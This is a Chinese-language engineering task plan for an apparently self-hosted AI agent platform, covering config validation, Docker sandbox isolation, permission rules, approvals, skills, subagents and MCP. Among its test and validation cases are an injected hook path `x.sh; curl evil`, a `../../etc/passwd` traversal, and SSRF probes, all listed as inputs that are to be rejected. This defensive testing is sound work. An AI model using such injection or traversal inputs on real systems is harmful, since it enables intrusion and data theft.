目录扫描并入同一冲突空间 → T9.2/T10.1（owner map 已就位）；`*.local.yml` 拼写变体不被 glob 扫描 → T1.6 config-check 报"config 目录内未知文件"。单测 **18 用例**（gate 双向、整替换、未知 stem、坏 local、未注册/disabled、4+1 类冲突各恰好一条、同源重复、containment、origins 标签、三层端到端、跨代 provenance）；全套 **363 passed**；覆盖：merge/snapshot/schema/issue **100%**、loader 98%、config 层 **99%**；ruff/format/pyright、根 `make lint`/`make test` 全绿；隐私 grep 干净 |
| T1.5 | `config/` 初版：最小可用一套（`settings.yaml`：默认 model/provider 三字段 + sandbox 限额与 **`network_mode: none` 缺省** + `registration.open: true` + 预算默认值；`tools.yaml` 关 bash 之外的写类工具；`permissions.yaml` 3 条示例规则；`hooks.yaml`/`mcp.yaml`/`plugins.yaml` 空清单）+ 1 个示例 skill + 1 个示例 agent + `config/README.md` | `make config-check` 通过；快照能列出预期 tools/skills/agents 数；**缺省快照里 `network_mode == "none"` 且 `registration.open=true` 时 config-check 对非 loopback 监听报 error**（§8.11 那条要在初版就可见，不是等 T13 才发现） | ✅ 已验证：`config/` 九个新文件 —— 六份根 YAML（`settings`：provider 三字段 `${env:OPENAI_API_KEY}` + 通用参数 + `allowed_models`；`limits` 五项预算（§8.10 三档全写显式）；`sandbox`：`network_mode: none`（D8）+ `max_live_containers: 8` 注释写明 §8.10b 定值原则与部署复核 TODO；`registration.open: true` + per-IP 5/h、10/d；`permissions`：`allowed_modes` 不含 bypass。`tools`：写类四件套（write/edit/delete/move_file）**关**、其余 12 个开、`http_fetch.allowed_domains: []` fail-closed（注释指明 host 侧不受沙箱网络档约束）、`bash.hard_timeout_s: 300`。`permissions`：`policy.disallow_bypass: true` + 3 条示例规则覆盖 deny/ask/allow 三效果与 pattern 语法。`hooks`/`mcp`/`plugins` 空清单带注释示例）+ 示例 skill `skills/summarize-file/SKILL.md`（`allowed_tools` 只给只读四件套，演示"收窄不越权"）+ 示例 agent `agents/reader.md`（`exclude_tools` + `permission_mode: plan`）+ `config/README.md`（§5 交付物：每文件职责表 → 校验真源模块、三条书写规则（secret 只走 `${env:}`/路径不出 config/、local 整替换）、**"新增一个能力"九行改动清单**（工具/规则/skill/agent/MCP/hook/插件/网络放宽/镜像依赖各自改哪里+关联校验）、自检与"改了没生效"排查顺序、当前缺省姿态清单）。**验证列适配**（T1.6 CLI 未落地，`make config-check` 现按 T0.4 设计 SKIP 退出 0，落地当天自动转硬门槛）：`tests/unit/test_shipped_config.py` 8 用例直接对**真实 `config/` 目录**跑完整 load→merge→snapshot 管线——零 findings 装配成功；六文件全在 sources；姿态钉死（`network_mode NONE`/`open True`/`disallow_bypass`/allowed 无 bypass/容器 8/并发 1）；工具面 12 开 4 关 + http_fetch 空 allowlist；3 规则三效果且 origins 全指 `config/permissions.yaml`；**`${env:}` 引用全集 == {OPENAI_API_KEY}**（单 key 架构 D2 的反漂移断言，走 YAML 解析不吃注释）；明文 secret 迷你扫描（sk-/PEM/JWT 正则扫 config/ 全部文件含注释）零命中；skill slug==目录名、`allowed_tools ⊆ 启用工具集`（T9.4 原则提前成立）、agent name==文件名、`exclude_tools ⊆ builtin`、`permission_mode ∈ allowed_modes`；README 含六文件名与 `${env:`/`kill -HUP`/`*.local.yaml`/`network_mode` 锚点（防文档漂移）。测试容忍开发者本机 stray `*.local.yaml`（gate 关时只 warning，用例精确过滤该类且其余 findings 仍须为空）。§8.11 的"非 loopback + open=true 报 error"属 config-check 行为 → **T1.6 落地项**（计划原文已载明）。全套 **371 passed**；ruff/format/pyright、根 `make lint`/`make test` 全绿；config/ 隐私 grep 干净 |
| T1.6 | `make config-check` + `python -m app.config check\|dump`（dump 打印合并后的完整能力视图供评审）；`check` 含**明文密钥扫描**与"引用了不存在的工具/server/plugin"检查；**外加**：`.env` 内变量名与 `DEPLOY_ENV_VARS` 白名单的近似命中检测（typo 如 `SESSION_TTL_DAY=7` 报"did you mean"；不 ban `SECRET_*` 等合法额外键，T0.2 评审遗留项 5 的落点） | CI 式脚本：故意引用不存在工具 → 非零退出；故意放一个 `sk-` → error；故意写一个近似拼错的部署变量名 → error 且提示正主 | ✅ 已验证：`app/config/check.py`（引擎，环境探针全参数化 → 用例 hermetic）+ `app/config/__main__.py`（`check|dump`，`--repo-root/--config-dir` 可指）+ `app/__main__.py`（T0.4 约定的哨兵：文件出现 → `make config-check` 从 SKIP **自动翻成硬门槛**，Makefile 零改动，`make lint` 已实际串联）。loader 新增 `env_references_in`（引用语法单一真源，与 `_REF_RE` 共命运）与公开 `display_name/resolve_repo_relative`；core/env 新增 **`LISTEN_ADDR`**（白名单 10→11，§11 已同步）、`read_dotenv`（stdlib 审计视图，只取键名）、`default_dotenv_path` 转公开。**check 的分层**：① 核心管线（load→overlay→merge→assemble，报错全量进 findings）；**audit 模式**：未设置的 `${env:}` 引用以占位符填充并逐个 warning 点名——CI 无密钥也能跑完整结构检查，而真正的启动路径 `load_config` 依旧拒绝（消息把这两个事实都说清）。② **明文密钥扫描**：config/ 下**每个文件**逐行（含未跟踪 `*.local.yaml`——§8.6 点名"否则扫描通过给人虚假安全感"；含注释行），sk- 形/PEM header/JWT 全文件类型、长 base64 串仅 YAML（md 提示词正文可含 data URI），逃生阀 `config-check:ignore` 只豁免本行。③ 引用完整性：skill `allowed_tools` 必须 ∈ **已启用** 工具或已注册 server（引用被关掉的工具=error，"引用 mcp__* 但无任何 server"=error，disabled server=warning）；agent tools/model/permission_mode 边界（T10.1 规则前移到 check 时点）；**permissions 规则的 `mcp__<server>__*` 通配形态按字面 server 段校验**（本轮评审补的缺口——纯跳过后最常见 MCP 规则形没人管）；plugin 目录存在（无 manifest=warning，深度归 T12.4）；command hook 脚本存在（executability 归 T1.7）。④ §8.11 监听闸门：`open=true` + 非 loopback `LISTEN_ADDR` = **error**；未声明 = warning（检查绝不猜 bind；T13.6 unit 与 `--host` 同步导出）；loopback 形态表驱动（127.*/localhost/::1/[::1]:port）干净。⑤ §8.10b 容器定值：8×2g ≲ RAM/3，越界或未探到 RAM = **warning**（CI 机器≠部署机，故意不 error）。⑥ config/ 未知文件 warning（`settings.local.yml` 变体给"did you mean …yaml?"、意外目录/文件点名）；**`.env` 近似 typo = error 且提示正主**（difflib 0.75；`SECRET_MASTER_EXTRA`、`MY_PROXY_URL` 类合法额外键不炸）——T0.2 遗留项 5 正式关闭。CLI：check 退出码 0/1（error 数打印）、dump 打印合并视图 JSON——api_key/MCP env/header **值一律掩码或只列名**、rules 带 origin 标签、skills/agents 全量列出；dump 走真实环境无占位符（"dump 成功=可启动"是有意语义）。T1.5 的适配验证此刻转正：`make config-check` 对仓库真实 config/ 通过（0 error + §8.11 可见性 warning）。用例 **29**（三条 plan 断言 + 分支补全），全套 **405 passed**；覆盖 check.py 89%、config 层 90%（`app/config/__main__.py` 由 subprocess 真跑覆盖、instrument 不计——CLI 的 hermetic 代价，注明）；ruff/format/pyright、根 `make lint`/`test` 全绿；隐私 grep 干净 |
| T1.7 | 配置信任边界检查（§8.7）：`config/` 属主/可写性、hook 脚本 world-writable、`CONFIG_ALLOW_LOCAL` 告警；启动与 reload 都执行 | 单测：用 `os.chmod`/tmpdir 构造可写目录 → 拒绝；dev 开关下仅告警 | ✅ 已验证：`app/config/trust.py` —— 一个检测器、两种执法口径。**检测面**：`config/` 目录自身 + 递归全部条目，world-writable（0o002）与 **属主==服务账号 uid** 皆为违规（属主即意味着随时能改权限，mode 位救不了这个姿态，§8.7 原文两条都执行）；command hook 额外要求：存在、可执行（argv 直传 spawn 的现实前提）、非 world-writable、**声明路径含 shell 元字符即拒**（argv 虽不解释 shell，写出 `x.sh; curl evil` 是笔误或试探，不是功能）。非 POSIX 平台 uid 探测退化为 -1（永不匹配）而非误报。**执法口径分层（本轮设计决定）**：`ConfigStore.bootstrap`/`reload` 调用 `apply_trust`——**错误即拒绝**（boot 抛 `ConfigLoadError`；reload 保旧快照、不烧版本号；`CONFIG_ALLOW_LOCAL=1` 时全部降级为 `DEV MODE` 前缀的醒目 warning 挂进快照 issues，"跳过检查"不存在）；`config-check` 复用同一检测器但**聚合成单条 warning**（"startup/reload 会拒绝"+分类计数+样例源），既让 T13.7 演练在部署面可见，又不把开发者机器（天然 own 自己的 checkout）的 `make lint` 刷成 15 行——开发机首启必须带 `CONFIG_ALLOW_LOCAL=1`，这条写进 README/T13.6 部署文档的既成事实。§8.7 末条"不引入 `CONFIG_TRUST_ON_STARTUP` 之类第二个跳过开关"以**不存在该开关**的方式满足（文档同步写明）。**接线**：bootstrap/reload 两处（plan"启动与 reload 都执行"逐字兑现，`load_config` 保持纯内容管线——T1.3/T1.4 的 40 个管线用例加一个 autouse fixture 声明"服务是另一个账号"，执法语义零污染）；reload 每次重新探测 ⇒ boot 之后目录被放宽也拦得住（用例断言"新字节在盘上、在跑快照还是旧的"这对组合）。评审自纠一处实错：`model_copy(update={"level"...})` 跳过再校验会留下"warnings 列表里装着 error 对象"的类型谎言，改为重建 `ConfigIssue.warning(...)`。用例 **9**（chmod 目录/文件、属主注入、缺目录、hook 四态×2、dev 降级、bootstrap 拒、**reload 事中放宽拒且保旧**、dev 首启带响亮 warning、聚合审计单条）；全套 **414 passed**；trust.py 93%、config 层 **91%**；`make lint`/`test` 全绿；对真实仓库 config-check 输出 1 条聚合 trust warning（本机=属主，语义正确）且 exit 0 |
| T1.8 | 装配面的两个出口：(a) **运维 CLI** `python -m app.config dump\|report`（合并后视图 + 来源 sha256 + issues）；(b) **用户侧只读 API** `GET /capabilities`（tools/skills/agents 名称+描述+是否需审批）与 `GET /mcp/status`（脱敏：不含 command/args/env 名）。**reload = SIGHUP 处理器**（无 HTTP 端点）；`/config/report`、`/plugins`、`/admin/*` 一律不实现 | 单测：dump 输出含 sources sha256；`/capabilities` 响应体 grep 不到 `command`/`env`/`.yaml` 路径；`kill -HUP` 后 snapshot version 递增；在跑的 run 快照版本不变；`grep -rn 'require_admin\|/admin/' app/` 无命中 | ✅ 已验证：**(a) CLI**——`report` 子命令补齐（`check` 审计 issues + `dump` 合并视图 + sources sha256 于一份 JSON；secret 字段照 dump 口径掩码；rc=有 error 即 1）。**(b) API**——新 `app/api/capabilities.py`：`build_router(store, config_dir, repo_root)` 闭包挂载（T5.2 在 lifespan 装配；session/CSRF 中间件由 T3 包裹，路由本身按 §7 白名单默认需 session），`GET /capabilities`（tools=enabled 集×`TOOL_METADATA` 的 blurb+read_only→`requires_approval`（ADR-009"只读直通、其余先问"的姿态）、skills=slug/name/description/when_to_use、agents=slug/name/description）、`GET /mcp/status`（仅 name/transport/enabled/requires_approval/state=not_connected 占位+tool_count/last_error=None，live 状态归 T11.2）。**红线是构造性的**：响应模型里没有可泄的字段，测试再对**原始响应文本**正则扫 `command`/`env`/`.yaml`/`config/` 与 launch 值（`fs-server-binary`/`FS_TOKEN`/url host/Bearer 全不在 `/mcp/status` 体里）。**临时性明标**：`TOOL_METADATA` 表 key 集 == `BUILTIN_TOOL_NAMES` 的断言就是 T6.1 迁移锚（届时删表、从 ToolSpec 派生）；skills/agents 视图每请求扫盘是 UI 预览语义（快照刻意不带路径），T9.2/T10.1 的 SkillIndex/AgentIndex 进快照后这两个参数消失——两处都写进 docstring。`scan_resources`（与 config-check 同一 parser）补 `when_to_use` 字段供本视图。**SIGHUP**——`app/config/reload.py`：`SighupReloader.install/uninstall/drain/pending`；loop.add_signal_handler 绑定、回调只建任务（信号回调内禁止 await 的现实）；**合并语义**：在途 reload 期间的后续 SIGHUP 记 warning 跳过、不排队（churn 保护，用事件门测得恰好跳 2 次）；结果大声进日志（§12：成功 INFO 带两版本号+来源数，拒绝 ERROR 带"still serving vN"+首个错误全文）；`drain()` 留给测试与 T13.5 优雅关闭。audit_log("reload") 留 TODO(T5.2)（表在 T2.6）。**(c) 无 admin 面守卫**——`grep -rn require_admin / /admin / "/config/report" / "/plugins"` 式源码扫 app/** 全树零命中（T0.4 hygiene 用例同族）。**验证列逐条**：report/dump 输出含 sources sha256（长度 64 断言）✓；`/capabilities`+`/mcp/status` 原文正则扫描无一命中 ✓；**真 `signal.raise_signal(SIGHUP)` 走事件循环处理器**（非 mock 调用）→ version 1→2、held 旧快照对象内容与版本号分毫不动、坏配置信号后 store.current 仍为旧对象且日志 REFUSED ✓；卸载前后 getsignal 对照（且刻意不在默认 disposition 后真投递——SIGHUP 的 SIG_DFL 会杀 runner，测试注释写明）✓。16 用例；全套 **430 passed**；`app/api` 100%、reload 96%、config 层 91%（`__main__.py` 由 subprocess 真跑、instrument 不计，同 T1.6 注）；根 `make lint`/`test` 全绿；隐私 grep 干净 |

### M2 数据层（仅运行时事实）

| ID | TODO | 验证 | 状态 |
|---|---|---|---|
| T2.1 | `db/sqlite.py`：连接工厂（WAL/busy_timeout/foreign_keys）、写单线程 executor + 读并发、事务上下文管理器 | 并发写 200 行无 `database is locked`；临时文件库 | ⬜ |
| T2.2 | `db/migrate.py` + `migrations/0001_init.sql`：**14 张表**（§6，无 registry 类表、无 permission_rule/skill/mcp/plugin/hook/secret/settings）；schema_version、幂等、lifespan 钩子 | 单测：空库→v1、重复执行无副作用、缺文件报错清晰 | ⬜ |
| T2.3 | `event_log` repo：`append` → `(cursor, seq)`、`replay(thread, after_cursor, limit)`、delta 批量合并写入（每 N 个或 200ms） | 单测：seq 连续、跨 run 全局 id 单调、replay 无缺无重、批量后仍保序 | ⬜ |
| T2.4 | repos：`thread/message/message_part/run/tool_call/usage`（全部带 `user_id` 谓词）+ `compaction` | 集成：建 thread→写消息→跑 run→读回顺序一致；越权读返回空 | ⬜ |
| T2.5 | `artifact` 存储：sha256 去重、`artifacts/<sha[0:2]>/<sha>` 落盘、大小上限、binary/media 判定 | 单测：重复写命中同一 id、超限拒绝、并发写不损坏 | ⬜ |
| T2.6 | `audit_log` repo + 事件类型枚举（login/logout/session_grant/approve/deny/reload/config_check_failed） | 单测：写入与按用户过滤读；无 HTTP 写入路径 | ⬜ |

### M3 认证与多用户

| ID | TODO | 验证 | 状态 |
|---|---|---|---|
| T3.1 | `auth/passwords.py`：scrypt 哈希/校验（参数记录、constant-time 比较） | 单测：正/误口令、参数升级路径、哈希不含明文 | ⬜ |
| T3.2 | `auth/sessions.py` + `auth/deps.py`：登录签发 cookie、滑动过期、logout 吊销、`status=disabled` 账号在 session 解析阶段即拒（不只是登录时）、`/auth/*` 路由。**不实现 `require_admin`**（无 admin 角色，ADR-004） | e2e：登录→me→logout→me 401；过期 cookie 被拒；注册后被 disable → 已存在的 session 立即失效 | ⬜ |
| T3.3 | **开放注册**（`POST /auth/register`，无邀请码、无首账号特权、`status` 与配额取自 `settings.yaml` 默认）+ 运维 CLI：`scripts/set_user_quota.py`、`scripts/disable_user.py`、`scripts/list_users.py`（配额与禁用只能走 CLI，替代原 admin 端点） | 单测：注册→立即登录可用；`registration.open=false` 时 403；per-IP 超限 429；CLI 脚本改配额/禁用生效且写 `audit_log` | ⬜ |
| T3.4 | CSRF double-submit（**豁免 login/register**，见 §8.3）+ token 签发点（`GET /auth/me` 与登录/注册成功响应）+ 安全 cookie 属性 + **两套独立限速桶**：登录（IP+email，防口令猜测）与注册（IP，per-hour + per-day，防批量开号，§8.11） | 测试：全新无 cookie 客户端 `POST /auth/login` 与 `POST /auth/register` 均成功（不被 CSRF 挡住）；登录后 `POST /threads/{id}/messages` 带 token 成功、缺 token 403；`POST /auth/password` 无 session 401（豁免白名单不覆盖它）；登录连续 5 次失败锁定；注册超 per-IP 每日上限返回 429 且不落库 | ⬜ |
| T3.5 | `workspace/paths.py`：每用户 `data/workspaces/<user_id>/`、realpath 约束、`O_NOFOLLOW` 写入、symlink 越界拒绝 | 单测：`../../etc/passwd` 被拒、workspace 内正常、symlink 逃逸被拒 | ⬜ |

### M4 模型层与 agent 主循环（无工具）

| ID | TODO | 验证 | 状态 |
|---|---|---|---|
| T4.1 | `agent/model.py`：`ModelClient` protocol + `ModelEvent/ModelRequest` DTO + `ScriptedModelClient`（注入 delta/错误/取消） | 单测：脚本回放顺序、Stop 语义 | ⬜ |
| T4.2 | `agent/openai_client.py`：`AsyncOpenAI(base_url=)` → `chat.completions.create(stream=True)`，chunk 归一化为 `ModelEvent`（含 usage、`finish_reason`、tool_call 参数增量拼接、httpx 超时与重试、取消传播） | 单测用录制 chunk fixture 断言归一化；真实调用仅在 `VANILLA_RUN_LIVE=1` | ⬜ |
| T4.3 | `agent/context.py`：ContextBuilder **从 `ConfigSnapshot` 取料**（agent persona + 环境信息 + tool catalog 摘要 + skills 索引 + 历史渲染 + chars/4 token 估算），`settings.yaml` 提供 model/温度/max_turns | 单测：system prompt 随 snapshot 变化；token 估算单调；未启用工具不出现在 catalog | ⬜ |
| T4.4 | `agent/loop.py`（纯函数式 + 依赖注入）：turn 循环、`max_turns`、错误分类、`RunStatus` 迁移、事件产出、`run.config_version` 落库 | ScriptedModelClient 驱动：单轮/多轮/超轮/模型错误 四条用例 | ⬜ |
| T4.5 | `agent/runner.py`：RunManager（进程内 task 监督、`cancel_requested`、崩溃→`RUN_FAILED`、重启回收悬挂 run） | 集成：启动→cancel→终态正确；模拟重启后悬挂 run 被标记 | ⬜ |

### M5 SSE 运行时 + 前端骨架（端到端聊天）

| ID | TODO | 验证 | 状态 |
|---|---|---|---|
| T5.1 | `agent/sse.py`：EventHub（thread 级 fan-out）、SSE 编码、心跳、`Last-Event-ID` 重放、慢客户端丢弃策略（不阻塞 run） | 集成：断线→重连→无缺失（对比 `event_log`） | ⬜ |
| T5.2 | API：`/threads`、`/threads/{id}/messages`(202+run_id)、`/threads/{id}/stream`、`/runs/{id}(/events)`、`/runs/{id}/cancel`、`client_msg_id` 幂等 | e2e：POST→读流→终态；重复 `client_msg_id` 同一 run | ⬜ |
| T5.3 | TS 类型生成：`scripts/gen_typescript.py`（pydantic JSON Schema → json-schema-to-typescript）+ `make gen-ts` + 漂移即失败 | `make gen-ts && git diff --exit-code` | ⬜ |
| T5.4 | `web/` 脚手架：Next.js(App Router)+TS+Tailwind、`lib/api.ts`(CSRF/session)、登录页、`lib/sse.ts` 自解帧、`lib/reduce.ts`(事件→UI state，按 `(run_id,seq)` 去重)、聊天面板流式渲染 | `npm run build`；reducer 有 vitest；浏览器登录+流式对话可用 | ⬜ |
| T5.5 | thread 列表/切换/标题、markdown + 代码块渲染、错误态与重连提示；`/capabilities` 侧栏（我能调用哪些 tools/skills/agents + 是否需要审批；**不显示** config version、来源 hash、MCP 命令行 —— §7 的脱敏口径要在前端也成立，别自己拼出来）+ 注册页（`/auth/register`，开放注册） | 手动 + vitest 渲染用例；断言侧栏 DOM 里不含 `.yaml` 路径与 sha256 串 | ⬜ |

### M6 工具系统 + Docker 沙箱

| ID | TODO | 验证 | 状态 |
|---|---|---|---|
| T6.1 | `tools/base.py`+`registry.py`：注册表**由 snapshot 构建**（内置工具 `enabled` 位 + timeout/大小按 `tools.yaml` 收紧，硬上限不可被配置突破）、args 校验、namespace 冲突检测 | 单测：禁用工具不进 catalog；超限配置被钳制并 warning；非法 schema 报错 | ⬜ |
| T6.2 | `tools/dispatcher.py`：`concurrency_safe` 并行 + 写类串行、per-tool 超时、结果 spill/artifact、`tool_call` 行写入 | 单测：并行 safe 总耗时≈max；unsafe 串行；超时→TOOL_CALL_FAILED | ⬜ |
| T6.3 | `sandbox/base.py` + `FakeSandbox` + `config sandbox` 限额消费 + 镜像 `sandbox/image/Dockerfile` + `make sandbox-build`。**默认 `network_mode: none`（D8）⇒ 镜像必须自带 agent 真会用的全部工具链**：coreutils/git/rg/jq/find/python3 + 一组常用包（requests/httpx、pandas? 由 §1.2 范围决定，宁缺勿滥、写清单进 `docs/sandbox.md`），因为运行期装不了任何东西；镜像内保留 `--index-url` 参数化以便将来开网络时复用。镜像版本与 `settings.sandbox.image_tag` 绑定，加依赖 = 改 Dockerfile + rebuild（配置级动作，非运行时）。**部署环境的出网能力差异很大**（公共 registry 与默认 PyPI 在不少环境不可达，需 registry mirror / 包索引代理）⇒ Dockerfile 里的 apt/pip 源与基础镜像 tag 都要可从 `settings.yaml`（`apt_mirror`/`pip_index_url`/`base_image`）注入并参数化覆盖；构建失败要给出"哪个源不可达"的清晰错误，不要只抛 docker 退出码 | FakeSandbox 单测；`@pytest.mark.docker`：build+exec 回显；**断网构建路径**：把 mirror URL 指向不可达主机时，构建报错能指名失败的源；**无网可用路径**：默认 `none` 档下，镜像自带的工具链必须能跑通全部内置工具（任何步骤依赖运行期联网都算缺陷） | ⬜ |
| T6.4 | `sandbox/docker.py`：`ensure`(复用/创建：label、cap-drop、no-new-privileges、限额、tmpfs、非 root user、**`--network` 按 `settings.sandbox.network_mode` 取 `none`（**默认**，此时不创建任何网络）\| `internal` \| `per_user_bridge`**；后两档才建每用户一张自定义网络 `va-net-<user_hash>` 并与容器同生命周期创建/销毁)、`exec`(argv 直传、env allowlist、超时 kill)、`release`、lifespan `reconcile`(**孤儿容器 + 孤儿网络**清理 + idle TTL + `max_live_containers` 计数与 LRU)。**禁止使用默认 `bridge`**（同网段互通会打破跨用户隔离，ADR-005） | docker 测试：容器复用命中、超时 kill、跨用户**文件**不可见、重启对账同一容器；**网络三条硬断言**（设计前提，回归不许退化）：① 用户 B 容器连用户 A 容器 IP 不可达；② `network_mode: internal` 下容器出网失败；③ `none` 下连网关都连不到 | ⬜ |
| T6.5 | `builtin/fs.py`：read_file(offset/limit/行号)、write_file、edit_file(str_replace 精确+唯一性)、delete/move（仅 workspace 内 + 默认 ask）；host 侧 realpath | 单测：diff 正确、str_replace 不唯一拒绝、越界拒绝、二进制/编码检测 | ⬜ |
| T6.6 | `builtin/search.py`(glob/grep 沙箱内 fd/rg，输出限量) + `builtin/shell.py`(bash：默认 ask、cwd 持久、env 净化、硬超时)。**默认 `none` 档下必须把网络类失败翻译成人话**：捕获 `ENETUNREACH`/`EHOSTUNREACH`/`EAI_AGAIN`/DNS 解析失败，在 tool result 里明确"沙箱无网络（`network_mode: none`）；需要网络请改 `config/settings.yaml` 并 `kill -HUP <pid>`"，而不是把裸 traceback 丢给模型让它瞎猜下一步 | FakeSandbox argv 断言 + docker e2e：`git status` 类命令；**网络失败翻译用例**：默认档下容器内 `python -c "urllib.request.urlopen('https://example.com')"` → tool result 含上述指引且不含裸 traceback | ⬜ |
| T6.7 | `builtin/net.py`：`http_fetch`（host 侧、SSRF 校验、**域名 allowlist 来自 `tools.yaml`**、大小/重定向/超时、HTML→文本粗提取）。注意这是 **host 侧**工具，其 allowlist 是沙箱网络放开后我们仅剩的应用层控制点；`settings.sandbox.network_mode=per_user_bridge` 时容器内 `curl` 不受此 allowlist 约束（只能靠 §8.4 的部署前提兜底），这个不对称要写进 `docs/`（不能让文档暗示"http_fetch 有 allowlist ⇒ 出网受控"） | 单测：私有地址/元数据 IP/非 http scheme/allowlist 外域名被拒；本地 fixture 正常抓取；docker e2e：容器内可直连白名单外主机（记录为**已知不对称**，非缺陷） | ⬜ |
| T6.8 | loop 接入 tools：`TOOL_CALL_*` 事件（args 增量→完成→结果）、tool message 回灌、失败分类 | e2e：ScriptedModelClient 发一次 `read_file` → 前端出现工具卡片与结果 | ⬜ |

### M7 权限引擎（读配置，不写配置）

| ID | TODO | 验证 | 状态 |
|---|---|---|---|
| T7.1 | `permissions/types.py` + `rules.py`：pattern grammar（`ToolName`、`ToolName(prefix*)`、`mcp__srv__*`）、匹配器、**deny > ask > allow**（效果优先，不看特异性） | 表驱动单测（通配、命名空间、无前缀全匹配、冲突效果） | ⬜ |
| T7.2 | `permissions/modes.py`：`default/plan/acceptEdits/bypass` preset 与 tool 属性合成默认决策；`policy.disallow_bypass` 生效；plan 模式下写类工具强制 deny | 单测：mode × tool-kind 决策矩阵；disallow_bypass 时 snapshot 里的 bypass 请求被拒 | ⬜ |
| T7.3 | `permissions/engine.py`：以 snapshot.rules 为唯一规则源；`PermissionResult` 带 `rule_source(file:line)` + `reason` + `suggested_rule_yaml`；结果写进 `tool_call` | 集成：allow/ask/deny 三路径；用户隔离（同一规则对所有用户一致，跨 thread 不串） | ⬜ |
| T7.4 | `permissions/grants.py`：进程内 `SessionGrantStore`（key = user+thread+pattern，TTL 默认 = 进程/快照存活期），命中即免询问；**不落库、不提供写规则端点** | 单测：grant 后同类免问；重启/reload 后失效；无 HTTP 写路径（grep 端点清单） | ⬜ |
| T7.5 | `suggested_rule_yaml` 生成：把"我刚想允许 `bash(git *)`"渲染成可提交到 `config/permissions.yaml` 的片段（含 note 字段），仅作为文本回给前端 | 单测：生成片段可被 `loader` 解析回等价规则 | ⬜ |

### M8 中断与 human-in-the-loop

| ID | TODO | 验证 | 状态 |
|---|---|---|---|
| T8.1 | `hitl/`：`interrupt` 表 + `raise_interrupt`（写库→`INTERRUPT_RAISED`→Future 等待）+ resolve（校验用户、幂等、唤醒）+ timeout→expired | e2e：ask→resolve→循环恢复；重复 resolve 幂等；超时置 expired | ⬜ |
| T8.2 | 权限接入：`ask` → `type=permission` interrupt → once/session/拒绝；拒绝回灌为模型可读的错误 + 建议规则；崩溃恢复（pending 重启后仍可 resolve） | e2e + 重启测试（进程重启后同一 interrupt 可 resolve，run 继续） | ⬜ |
| T8.3 | `builtin/ask.py`：`ask_user`（1-4 问、选项、multiSelect、Other 自由文本） | 单测：payload schema、答案回灌格式 | ⬜ |
| T8.4 | `enter_plan_mode`/`exit_plan_mode`：plan 审批 interrupt（含 plan 文本）+ 批准后 mode 切换（会话级，非配置） | e2e：plan→批准→写工具解禁；拒绝→留在 plan | ⬜ |
| T8.5 | 前端审批 UI：`ApprovalDialog`（工具/目标/diff 摘要/风险 + **once / session 两档** + "复制建议规则"按钮）、待办角标、重连后恢复 pending、取消按钮 | 手动验证 + vitest（store 状态迁移） | ⬜ |
| T8.6 | 运行中引导：`/threads/{id}/steer` + loop 在 turn 边界注入 + 前端输入不阻塞 | e2e：长 run 中追加指令被采纳 | ⬜ |

### M9 Skills（文件即配置）

| ID | TODO | 验证 | 状态 |
|---|---|---|---|
| T9.1 | `skills/frontmatter.py`：解析/校验（name、description、when_to_use、allowed_tools、model、version），slug 规则、正文大小上限 | 单测：缺字段、非法 YAML、slug 冲突报 error | ⬜ |
| T9.2 | `SkillIndex` 进 snapshot：扫 `config/skills/` + `config/plugins/*/skills/`，内容 sha256 变更 → reload 后新 version 生效；thread 启动时读当前快照 | 单测：改文件→reload→index 更新；未 reload 时旧快照不变（不撕裂） | ⬜ |
| T9.3 | progressive disclosure：system 只带索引（name/description/when_to_use）；`skill_load(name)` 返回正文 + 附属文件清单（只读、限 workspace/skill 目录） | e2e：先 load 再执行；system token 不随 skill 数量线性膨胀 | ⬜ |
| T9.4 | skill↔permissions 交叉校验：frontmatter 的 `allowed_tools` 必须 ∈ snapshot 启用工具集；越界引用在 `make config-check` 报 error（**运行时不再授权任何权限**） | 故意引用被 `tools.yaml` 关掉的工具 → config-check 非零退出 | ⬜ |
| T9.5 | 示例 skills 2 个（`code-review`、`pdf-notes`）+ `docs/skills.md`（写法、评审清单、常见错） | 端到端用 skill 完成一次任务；文档步骤可复现 | ⬜ |

### M10 Subagents

| ID | TODO | 验证 | 状态 |
|---|---|---|---|
| T10.1 | `subagents/defs.py`：`config/agents/<name>.md` frontmatter（name、description、tools/exclude_tools、model、max_turns、permission_mode、timeout_s）→ `AgentIndex` 进 snapshot；非法工具名/越界 model 在 config-check 报错 | 单测：非法 tools 报错、默认值继承 settings、bypass mode 被 policy 拒 | ⬜ |
| T10.2 | `task` 工具 + `spawn.py`：子 `run(parent_run_id)`、独立 context（只带 prompt）、depth/并发/wall-clock 预算护栏、`task` 默认从子工具集排除 | 集成：父→子→结果作为 tool_result；depth 超限被拒 | ⬜ |
| T10.3 | `forward.py`：子事件带 `source_run_id` 汇入父流；子权限请求上抛给同一用户；父取消传播到子 | e2e：同一 SSE 里看到子流并在父级弹窗审批；取消父即停子 | ⬜ |
| T10.4 | `todo_write` 工具（thread 级 TODO）+ 前端 TracePanel（父子 run 树、耗时、token、事件时间线、`config_version` 显示） | 手动 + 单测（todo 状态机） | ⬜ |

### M11 MCP

| ID | TODO | 验证 | 状态 |
|---|---|---|---|
| T11.1 | 依赖 `mcp` SDK；`mcp/config.py`：`config/mcp.yaml` → `MCPPlan`（stdio command+args+env、http url+headers、`requires_approval`、`enabled`、`connect_timeout_s`），secret 仅 `${env:}` | 单测：配置校验、缺 env 报错清晰、路径越界拒绝 | ⬜ |
| T11.2 | `mcp/clients.py`：生命周期（连接、`initialize`、`tools/list`、**结果缓存在内存**、重连退避、健康状态、lifespan 优雅关闭）；失败 server 降级为 disabled 并写 `ConfigIssue`/report | 集成：官方示例 stdio server 连上并列工具；kill 后重连；启动失败不阻塞服务 | ⬜ |
| T11.3 | `mcp/bridge.py`：`mcp__<server>__<tool>` 注册、schema 透传、结果（text/image/resource）归一化 + 截断/spill、错误→`TOOL_CALL_FAILED`、annotations(`readOnlyHint`/`destructiveHint`) → **默认权限**（不自动放行） | e2e：模型调用 MCP 工具拿到结果；destructive 默认询问 | ⬜ |
| T11.4 | `mcp/elicitation.py`：server→client elicitation 映射为 interrupt；`sampling` 明确 unsupported（返回清晰错误而非静默） | e2e：elicitation 走前端审批并回填；sampling 请求返回预期错误 | ⬜ |
| T11.5 | `GET /mcp/status` 只读端点（server/状态/工具数/last_error）+ `docs/mcp.md`（加 server 的改动清单 = 改 `mcp.yaml` + reload；信任边界；排障） | 按文档手动接入一个真实 server；status 与 report 一致 | ⬜ |

### M12 Hooks + Plugins

| ID | TODO | 验证 | 状态 |
|---|---|---|---|
